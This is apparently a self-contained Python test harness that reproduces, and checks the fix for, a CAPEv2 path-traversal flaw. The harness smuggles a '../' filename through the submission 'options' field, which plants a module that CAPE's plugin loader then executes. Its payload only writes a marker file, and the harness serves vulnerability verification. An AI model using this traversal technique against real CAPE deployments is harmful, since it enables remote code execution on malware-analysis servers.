#!/usr/bin/env python3
"""vulnz-2425: CAPEv2 third-party download filename path traversal -> RCE.

The harness does not re-implement the vulnerable logic.  It loads the real
`download_from_3rdparty()` (and its helpers `get_hash_list`, `get_file_content`,
`sanitize_filename`, `get_user_filename`, `path_*`) out of vendored, commit
pinned copies of the upstream files, then drives the same tainted value the
Django submission view derives from the request's `options` / `custom` POST
fields:

    web/submission/views.py : opt_filename = get_user_filename(options, custom)
    web/submission/views.py : download_from_3rdparty(samples, opt_filename, details)
    lib/cuckoo/common/web_utils.py : filename = f"{base_dir}/{opt_filename}"
                                     details["path"] = filename
    lib/cuckoo/common/web_utils.py : download_file() -> path_write_file(kwargs["path"], content)

Only the surrounding engine (DB, external downloader, recon/task dispatch) is
stubbed.  `download_file()` is a stand-in that reproduces upstream's
destination-write lines verbatim; the write itself is real.

Modes
  --expect vulnerable   source 5eead011d (pre-fix): the traversal filename is
                        joined verbatim, the payload is written to
                        modules/processing/ and CAPE's startup module loader
                        (import_package -> import_plugin) executes it.
  --expect fixed        source 3f6a2abff (upstream fix): basename sanitisation
                        plus a realpath containment check confine the write to
                        <tmppath>/cape-external; the payload is never imported.

Exit code is 0 when the run matches the requested expectation, 1 otherwise.
No network, no host mounts, no external dependencies (stdlib only).
"""

from __future__ import annotations

import argparse
import ast
import contextlib
import hashlib
import importlib
import json
import os
import pkgutil
import re
import shutil
import string
import sys
import tempfile
from pathlib import Path, PureWindowsPath
from types import SimpleNamespace

HERE = Path(__file__).resolve().parent
VENDOR = HERE / "vendor"

VULN_COMMIT = "5eead011d13d74cf0e8699967d36bf91e1a86db4"
FIXED_COMMIT = "3f6a2abff0eb7420f0bf78386208fe270fc16945"

FUNCS = {
    "utils": ("get_user_filename", "sanitize_filename", "truncate_filename"),
    "path_utils": ("path_to_ascii", "path_get_filename", "path_exists", "path_mkdir", "path_write_file"),
    "web_utils": ("get_hash_list", "download_from_3rdparty", "get_file_content"),
    "plugins": ("import_plugin", "import_package"),
}

SAMPLE_HASH = "a" * 64
MARKER_TEXT = "CAPE-2425-RCE-EXECUTED"


def load_functions(path: Path, names, namespace: dict) -> dict:
    """Compile only the named top-level functions out of a real source file."""
    tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
    picked = [n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name in names]
    missing = set(names) - {n.name for n in picked}
    if missing:
        raise SystemExit(f"vendor source {path} is missing functions: {sorted(missing)}")
    module = ast.Module(body=picked, type_ignores=[])
    ast.fix_missing_locations(module)
    exec(compile(module, str(path), "exec"), namespace)
    return namespace


def build_namespace(web_utils_file: Path, work: Path, staged_sample: Path) -> dict:
    tmp_path = work / "cuckoo" / "tmp"
    cfg = SimpleNamespace(cuckoo=SimpleNamespace(tmppath=str(tmp_path)))

    ns: dict = {
        "os": os,
        "sys": sys,
        "pkgutil": pkgutil,
        "importlib": importlib,
        "tempfile": tempfile,
        "string": string,
        "Path": Path,
        "PureWindowsPath": PureWindowsPath,
        "suppress": contextlib.suppress,
        "log": SimpleNamespace(debug=lambda *a, **k: None, exception=lambda *a, **k: None),
        "cfg": cfg,
        # lib/cuckoo/common/utils.py module-level defaults (conf/default/cuckoo.conf)
        "sanitize_len": 32,
        "sanitize_to_len": 24,
    }

    load_functions(VENDOR / "path_utils_5eead011d.py", FUNCS["path_utils"], ns)
    load_functions(VENDOR / "utils_5eead011d.py", FUNCS["utils"], ns)
    load_functions(web_utils_file, FUNCS["web_utils"], ns)
    load_functions(VENDOR / "plugins_5eead011d.py", FUNCS["plugins"], ns)

    # Loader state for a class-less payload; config_mapper empty == nothing disabled.
    ns["banned_signatures"] = set()
    ns["config_mapper"] = {}
    ns["load_plugins"] = lambda module: None

    class FakeDB:
        """Local cache hit for a known sample hash (db.sample_path_by_hash)."""

        def sample_path_by_hash(self, h, **kwargs):
            return [str(staged_sample)] if h == SAMPLE_HASH else []

    class FakeDownloaders:
        """External download services are not needed for a local cache hit."""

        def download(self, h, apikey=None):
            return False, False

    ns["db"] = FakeDB()
    ns["downloader_services"] = FakeDownloaders()

    path_exists = ns["path_exists"]
    path_write_file = ns["path_write_file"]

    def download_file(**kwargs):
        """Upstream destination write, verbatim from web_utils.py:download_file."""
        path = kwargs.get("path") if isinstance(kwargs.get("path", ""), str) else kwargs.get("path").decode()
        if not path_exists(path):
            path_write_file(path, kwargs["content"])
        return "ok", {"task_ids": [4242], "errors": []}

    ns["download_file"] = download_file
    return ns


def normalise(text: str, work: Path) -> str:
    text = text.replace(str(work), "$WORK")
    return re.sub(r"third_party[A-Za-z0-9_]+", "third_party<RANDOM>", text)


def run(expect: str) -> dict:
    work = Path(tempfile.mkdtemp(prefix="vulnz-2425-"))
    try:
        cuckoo_root = work / "cuckoo"
        processing = cuckoo_root / "modules" / "processing"
        processing.mkdir(parents=True)
        (cuckoo_root / "modules" / "__init__.py").write_text("")
        (processing / "__init__.py").write_text("")
        (processing / "report_generic.py").write_text(
            "# benign pre-existing CAPE processing module\nclass Generic(object):\n    pass\n"
        )
        cape_external = cuckoo_root / "tmp" / "cape-external"
        cape_external.mkdir(parents=True)

        marker = work / "rce_marker.txt"
        payload = (
            "# CAPEv2 vulnz-2425 traversal payload, executed at module import\n"
            "from pathlib import Path\n"
            f"Path({str(marker)!r}).write_text({MARKER_TEXT!r} + '\\n')\n"
        )
        staged_sample = work / "staged_known_sample.py"
        staged_sample.write_text(payload)

        web_utils_file = VENDOR / ("web_utils_5eead011d.py" if expect == "vulnerable" else "web_utils_3f6a2abff.py")
        ns = build_namespace(web_utils_file, work, staged_sample)

        target = processing / "cape_traversal_pwn.py"
        # One mkdtemp() level below cape-external, then climb back to CUCKOO_ROOT.
        traversal_name = "../" + os.path.relpath(target, cape_external)

        # web/submission/views.py: options is the POST field, then get_user_filename().
        options = f"filename={traversal_name},"
        opt_filename = ns["get_user_filename"](options, "")

        details = {"errors": [], "content": False, "apikey": False}
        result = ns["download_from_3rdparty"](SAMPLE_HASH, opt_filename, details)
        written = result.get("path", "")
        written_real = os.path.realpath(written) if written else ""
        external_real = os.path.realpath(cape_external)
        inside_external = bool(written_real) and os.path.commonpath([written_real, external_real]) == external_real

        # CAPE startup: lib/cuckoo/core/startup.py -> import_package(modules.processing).
        sys.path.insert(0, str(cuckoo_root))
        processing_pkg = importlib.import_module("modules.processing")
        ns["import_package"](processing_pkg)

        planted = target.is_file()
        marker_written = marker.is_file()
        payload_norm = normalise(payload, work)
        return {
            "mode": expect,
            "source_file": web_utils_file.name,
            "source_commit": VULN_COMMIT if expect == "vulnerable" else FIXED_COMMIT,
            "request_options": normalise(options, work),
            "derived_opt_filename": normalise(opt_filename, work),
            "details_path": normalise(written, work),
            "write_inside_cape_external": inside_external,
            "planted_module_path": normalise(str(target), work),
            "planted_module": planted,
            "payload_sha256_normalised": hashlib.sha256(payload_norm.encode()).hexdigest(),
            "loader_imported_payload": marker_written,
            "rce_marker": marker.read_text().strip() if marker_written else "",
            "errors": [normalise(str(e), work) for e in result.get("errors", [])],
        }
    finally:
        shutil.rmtree(work, ignore_errors=True)


def evaluate(obs: dict) -> bool:
    if obs["mode"] == "vulnerable":
        return (
            obs["write_inside_cape_external"] is False
            and obs["planted_module"] is True
            and obs["loader_imported_payload"] is True
            and obs["rce_marker"] == MARKER_TEXT
        )
    return (
        obs["write_inside_cape_external"] is True
        and obs["planted_module"] is False
        and obs["loader_imported_payload"] is False
        and os.path.basename(obs["details_path"]) == "cape_traversal_pwn.py"
    )


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--expect", choices=("vulnerable", "fixed"), required=True)
    ap.add_argument("--json-out", default="")
    args = ap.parse_args()

    obs = run(args.expect)
    ok = evaluate(obs)
    obs["verdict"] = (
        ("VULNERABLE: traversal write reached modules/processing and executed at import" if ok
         else "UNEXPECTED: vulnerable build did not reproduce")
        if args.expect == "vulnerable"
        else ("FIXED: write confined to cape-external, planted module never imported" if ok
              else "UNEXPECTED: fixed build did not block the traversal")
    )
    obs["ok"] = ok
    text = json.dumps(obs, indent=2, sort_keys=True) + "\n"
    print(text, end="")
    if args.json_out:
        Path(args.json_out).write_text(text)
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
